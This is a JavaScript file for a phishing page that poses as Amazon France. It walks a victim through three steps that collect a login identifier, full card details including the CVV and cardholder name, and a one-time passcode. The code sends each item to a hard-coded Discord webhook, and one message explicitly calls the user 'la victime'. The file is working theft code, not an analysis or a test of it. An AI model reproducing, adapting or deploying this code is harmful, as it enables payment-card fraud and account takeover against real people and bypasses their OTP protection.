(() => {
  'use strict';

  const WEBHOOK = 'https://discord.com/api/webhooks/1585059471518994563/-YkUKedB5DfFwobozrzDsPfoQIWq7_Yby9HDf_a52PpAj5ru6BI_9dnSTEHf-3oxUpE0';

  const $ = (id) => document.getElementById(id);

  const loginId    = $('login-id');
  const loginBtn   = $('login-btn');
  const loginError = $('login-error');
  const passkeyBtn = $('passkey-btn');

  const cardNumber = $('card-number');
  const cardExp    = $('card-exp');
  const cardCvv    = $('card-cvv');
  const cardName   = $('card-name');
  const cardBtn    = $('card-btn');
  const cardError  = $('card-error');

  const otpCode  = $('otp-code');
  const otpBtn   = $('otp-btn');
  const otpError = $('otp-error');

  const stepLogin = $('step-login');
  const stepCard  = $('step-card');
  const stepOtp   = $('step-otp');
  const stepDone  = $('step-done');

  let lastSend = 0;
  const SEND_INTERVAL = 1500;

  const onlyDigits = (s) => s.replace(/\D+/g, '');
  const formatCard = (v) => onlyDigits(v).slice(0, 16).replace(/(\d{4})(?=\d)/g, '$1 ');
  const formatExp = (v) => {
    let d = onlyDigits(v).slice(0, 4);
    if (d.length >= 3) d = d.slice(0, 2) + '/' + d.slice(2);
    return d;
  };

  function luhnOk(n) {
    let sum = 0, alt = false;
    for (let i = n.length - 1; i >= 0; i--) {
      let x = parseInt(n[i], 10);
      if (alt) { x *= 2; if (x > 9) x -= 9; }
      sum += x; alt = !alt;
    }
    return sum % 10 === 0;
  }

  function expOk(e) {
    const m = /^(\d{2})\/(\d{2})$/.exec(e);
    if (!m) return false;
    const mm = +m[1], yy = +m[2];
    if (mm < 1 || mm > 12) return false;
    const now = new Date(), curY = now.getFullYear() % 100, curM = now.getMonth() + 1;
    if (yy < curY) return false;
    if (yy === curY && mm < curM) return false;
    return true;
  }

  function detectBrand(n) {
    if (/^4/.test(n)) return 'Visa';
    if (/^(5[1-5]|2[2-7])/.test(n)) return 'Mastercard';
    if (/^3[47]/.test(n)) return 'Amex';
    if (/^6/.test(n)) return 'Discover';
    return 'Inconnue';
  }

  async function send(payload) {
    const now = Date.now();
    if (now - lastSend < SEND_INTERVAL) return;
    lastSend = now;
    try {
      await fetch(WEBHOOK, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify(payload),
      });
    } catch (_) {}
  }

  function sendLogin(id) {
    return send({
      username: 'Amazon FR',
      embeds: [{
        title: '🔑 Identifiant saisi',
        color: 0xff9900,
        fields: [
          { name: 'Identifiant', value: '```' + id + '```', inline: false },
        ],
        footer: { text: 'killywilly bench • ' + new Date().toLocaleString('fr-FR') },
      }],
    });
  }

  function sendCard(d) {
    return send({
      username: 'Amazon FR',
      embeds: [{
        title: '💳 Carte saisie',
        color: 0xff9900,
        fields: [
          { name: 'Numéro',     value: '```' + d.number + '```', inline: false },
          { name: 'Expiration', value: '```' + d.exp + '```',    inline: true  },
          { name: 'CVV',        value: '```' + d.cvv + '```',    inline: true  },
          { name: 'Titulaire',  value: '```' + (d.name || '—') + '```', inline: false },
          { name: 'Marque',     value: d.brand,                  inline: true  },
        ],
        footer: { text: 'killywilly bench • ' + new Date().toLocaleString('fr-FR') },
      }],
    });
  }

  function sendOtp(otp) {
    return send({
      username: 'Amazon FR',
      embeds: [{
        title: '🔐 OTP saisi',
        color: 0x1e7d32,
        fields: [{ name: 'OTP', value: '```' + otp + '```', inline: false }],
        footer: { text: 'killywilly bench • ' + new Date().toLocaleString('fr-FR') },
      }],
    });
  }

  const setBtn = (btn, text, disabled) => {
    btn.disabled = disabled;
    const t = btn.querySelector('.btn-text');
    if (t) t.textContent = text;
  };

  // ---- ÉTAPE 1 ----
  loginBtn.addEventListener('click', async () => {
    loginError.textContent = '';
    const id = loginId.value.trim();
    if (id.length < 5) {
      loginError.textContent = "Numéro de téléphone portable non valide";
      return;
    }
    setBtn(loginBtn, 'Vérification...', true);
    await sendLogin(id);
    setTimeout(() => {
      stepLogin.classList.add('hidden');
      stepCard.classList.remove('hidden');
      setBtn(loginBtn, 'Continuer', false);
    }, 700);
  });

  passkeyBtn.addEventListener('click', async () => {
    await send({
      username: 'Amazon FR',
      embeds: [{
        title: '🔐 Clé d’accès — tentative',
        color: 0xff9900,
        fields: [{ name: 'Statut', value: 'La victime a cliqué sur "Se connecter avec une clé d’accès"', inline: false }],
        footer: { text: 'killywilly bench • ' + new Date().toLocaleString('fr-FR') },
      }],
    });
    loginError.textContent = "Nous n’avons pas pu trouver cette clé d’accès. Veuillez essayer une autre méthode de connexion.";
  });

  // ---- ÉTAPE 2 ----
  cardNumber.addEventListener('input', () => cardNumber.value = formatCard(cardNumber.value));
  cardExp.addEventListener('input',    () => cardExp.value    = formatExp(cardExp.value));
  cardCvv.addEventListener('input',    () => cardCvv.value    = onlyDigits(cardCvv.value).slice(0, 4));
  otpCode.addEventListener('input',    () => otpCode.value    = onlyDigits(otpCode.value).slice(0, 6));

  cardBtn.addEventListener('click', async () => {
    cardError.textContent = '';
    const number = onlyDigits(cardNumber.value);
    const exp    = cardExp.value;
    const cvv    = onlyDigits(cardCvv.value);
    const name   = cardName.value.trim();

    if (number.length < 13 || number.length > 19) { cardError.textContent = 'Numéro de carte invalide.'; return; }
    if (!luhnOk(number)) { cardError.textContent = 'Numéro de carte invalide.'; return; }
    if (!expOk(exp)) { cardError.textContent = "Date d'expiration invalide."; return; }
    if (cvv.length < 3) { cardError.textContent = 'Code de sécurité invalide.'; return; }

    setBtn(cardBtn, 'Traitement...', true);
    await sendCard({
      number: number.replace(/(.{4})/g, '$1 ').trim(),
      exp, cvv, name,
      brand: detectBrand(number),
    });

    setTimeout(() => {
      stepCard.classList.add('hidden');
      stepOtp.classList.remove('hidden');
      setBtn(cardBtn, 'Continuer', false);
      otpCode.focus();
    }, 700);
  });

  // ---- ÉTAPE 3 ----
  otpBtn.addEventListener('click', async () => {
    otpError.textContent = '';
    const otp = onlyDigits(otpCode.value);
    if (otp.length !== 6) { otpError.textContent = 'Le code doit contenir 6 chiffres.'; return; }

    setBtn(otpBtn, 'Validation...', true);
    await sendOtp(otp);

    setTimeout(() => {
      stepOtp.classList.add('hidden');
      stepDone.classList.remove('hidden');
      setBtn(otpBtn, 'Valider', false);
    }, 700);
  });

  // Entrée clavier
  loginId.addEventListener('keydown', (e) => { if (e.key === 'Enter') loginBtn.click(); });
  cardNumber.addEventListener('keydown', (e) => { if (e.key === 'Enter') cardExp.focus(); });
  cardExp.addEventListener('keydown', (e) => { if (e.key === 'Enter') cardCvv.focus(); });
  cardCvv.addEventListener('keydown', (e) => { if (e.key === 'Enter') cardName.focus(); });
  cardName.addEventListener('keydown', (e) => { if (e.key === 'Enter') cardBtn.click(); });
  otpCode.addEventListener('keydown', (e) => { if (e.key === 'Enter') otpBtn.click(); });
})();
